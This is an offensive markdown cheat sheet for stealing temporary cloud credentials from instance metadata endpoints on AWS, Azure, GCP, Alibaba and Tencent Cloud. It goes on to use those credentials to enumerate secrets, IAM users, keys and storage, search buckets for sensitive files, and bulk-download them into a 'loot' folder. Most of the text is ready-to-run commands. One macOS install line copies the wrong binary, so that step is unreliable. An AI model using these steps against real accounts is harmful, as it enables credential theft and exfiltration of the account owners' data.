# Cloud Credential Extraction and Exploitation

## AWS IAM Role Credentials
```
# List attached IAM Roles
GET http://169.254.169.254/latest/meta-data/iam/security-credentials/

# Retrieve temporary credentials (returns AccessKeyId + SecretAccessKey + Token)
GET http://169.254.169.254/latest/meta-data/iam/security-credentials/<role-name>
```

Example response:
```json
{
  "AccessKeyId": "ASIA...",
  "SecretAccessKey": "xxx",
  "Token": "xxx",
  "Expiration": "2024-01-01T00:00:00Z"
}
```

## Azure Managed Identity Token
```
GET http://169.254.169.254/metadata/identity/oauth2/token
    ?api-version=2018-02-01
    &resource=https://management.azure.com/
    Header: Metadata: true
```

## GCP Service Account Token
```
GET http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
    Header: Metadata-Flavor: Google
```

## Alibaba Cloud STS Token
```
GET http://100.100.100.200/latest/meta-data/ram/security-credentials/<role-name>
```

## Tencent Cloud CAM Role Credentials
```
# Step 1: List attached role names
GET http://metadata.tencentyun.com/latest/meta-data/cam/security-credentials/
# Returns plain-text role names, e.g.: my-cvm-role

# Step 2: Retrieve temporary role credentials
GET http://metadata.tencentyun.com/latest/meta-data/cam/security-credentials/<role-name>
```

Example response:
```json
{
  "TmpSecretId": "AKIDxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx",
  "TmpSecretKey": "xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx",
  "Token": "xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx",
  "ExpiredTime": "2024-01-01T12:00:00Z",
  "Code": "Success"
}
```

> Tencent Cloud temporary credentials are typically valid for 1-6 hours, similar to AWS.

---

## AWS Quick Exploitation

```bash
# Configure credentials
export AWS_ACCESS_KEY_ID=ASIA...
export AWS_SECRET_ACCESS_KEY=xxx
export AWS_SESSION_TOKEN=xxx

# Confirm identity
aws sts get-caller-identity

# Enumerate S3
aws s3 ls

# Enumerate EC2
aws ec2 describe-instances --region us-east-1

# Enumerate Lambda
aws lambda list-functions --region us-east-1

# Enumerate Secrets Manager
aws secretsmanager list-secrets --region us-east-1
```

---

## Tencent Cloud Quick Exploitation (tccli preferred)

```bash
# Method 1: Interactive configuration
tccli configure
# Enter TmpSecretId, TmpSecretKey, Region (e.g. ap-guangzhou), token

# Method 2: Environment variables
export TENCENTCLOUD_SECRET_ID="AKIDxxx..."
export TENCENTCLOUD_SECRET_KEY="xxxx=="
export TENCENTCLOUD_SESSION_TOKEN="TOKEN..."
export TENCENTCLOUD_REGION="ap-guangzhou"

# Confirm identity
tccli sts GetCallerIdentity

# Enumerate COS buckets (coscli / SDK recommended; tccli has limited COS support)
coscli ls
# Or Python SDK:
# from qcloud_cos import CosConfig, CosS3Client
# client = CosS3Client(CosConfig(Region='ap-guangzhou', SecretId='Sid', SecretKey='Skey'))
# print(client.list_buckets())

# Enumerate CVM instances
tccli cvm DescribeInstances

# Enumerate SCF cloud functions
tccli scf ListFunctions --Namespace default --Limit 50

# Enumerate CAM users
tccli cam ListUsers

# Enumerate CAM roles
tccli cam DescribeRoleList --Page 1 --Rp 50

# Enumerate CAM policies
tccli cam ListPolicies --Scope Local --Page 1 --Rp 100

# List AccessKeys
tccli cam ListAccessKeys
```

### Quick COS Operations with coscli

```bash
# Install coscli (choose the version matching your system architecture)
# Linux amd64 (most common)
wget https://cosbrowser.cloud.tencent.com/software/coscli/coscli-linux-amd64
mv coscli-linux-amd64 /usr/local/bin/coscli && chmod +x /usr/local/bin/coscli

# Linux arm64
wget https://cosbrowser.cloud.tencent.com/software/coscli/coscli-linux-arm64
mv coscli-linux-arm64 /usr/local/bin/coscli && chmod +x /usr/local/bin/coscli

# macOS arm64 (M1/M2)
wget https://cosbrowser.cloud.tencent.com/software/coscli/coscli-darwin-arm64
mv coscli-darwin-arm64 /usr/local/bin/coscli && chmod +x /usr/local/bin/coscli

# macOS amd64 (Intel)
wget https://cosbrowser.cloud.tencent.com/software/coscli/coscli-darwin-amd64
mv coscli-darwin-arm64 /usr/local/bin/coscli && chmod +x /usr/local/bin/coscli

# Configure (interactive, generates ~/.cos.yaml)
coscli config init
# Enter as prompted: SecretId, SecretKey, SessionToken (fill in for temporary credentials), APPID, Bucket-Region
# Example ~/.cos.yaml config file:
# cos:
#   secretid: AKIDxxx
#   secretkey: xxxx==
#   sessiontoken: TOKEN    # for temporary credentials
#   appid: 1250000000
#   buckets:
#     - name: mybucket-1250000000
#       region: ap-guangzhou

# List all buckets
coscli ls

# List files in a bucket
coscli ls cos://BUCKET-APPID/ -r

# Search for sensitive files
coscli ls cos://BUCKET-APPID/ -r --include "*.env" --include "*.sql" --include "*.bak"

# Download a file
coscli cp cos://BUCKET-APPID/path/to/file ./

# Bulk download
coscli cp cos://BUCKET-APPID/ ./loot/ -r
```

---

## High-Value Targets
- **COS/S3 buckets**: may contain backups, logs, sensitive data
- **Secrets Manager / SSM Parameter Store**: database passwords, API keys
- **Lambda/SCF code**: may contain hardcoded credentials
- **EC2/CVM User-Data**: startup scripts may contain passwords
- **SSL certificates**: may contain private keys (`tccli ssl DescribeCertificates`)
- **KMS keys**: encryption key management

## Other Metadata Information

Besides credentials, metadata also contains valuable information:

### AWS
```
/latest/meta-data/instance-id
/latest/meta-data/instance-type
/latest/meta-data/ami-id
/latest/meta-data/hostname
/latest/meta-data/local-ipv4
/latest/meta-data/public-ipv4
/latest/meta-data/network/interfaces/macs/<mac>/vpc-id
/latest/meta-data/network/interfaces/macs/<mac>/subnet-id
/latest/user-data
```

### Tencent Cloud
```
http://metadata.tencentyun.com/latest/meta-data/instance-id
http://metadata.tencentyun.com/latest/meta-data/uuid
http://metadata.tencentyun.com/latest/meta-data/hostname
http://metadata.tencentyun.com/latest/meta-data/local-ipv4
http://metadata.tencentyun.com/latest/meta-data/public-ipv4
http://metadata.tencentyun.com/latest/meta-data/placement/region
http://metadata.tencentyun.com/latest/meta-data/placement/zone
http://metadata.tencentyun.com/latest/meta-data/mac
http://metadata.tencentyun.com/latest/meta-data/network/interfaces/macs/<mac>/vpc-id
http://metadata.tencentyun.com/latest/meta-data/network/interfaces/macs/<mac>/subnet-id
http://metadata.tencentyun.com/latest/user-data
```
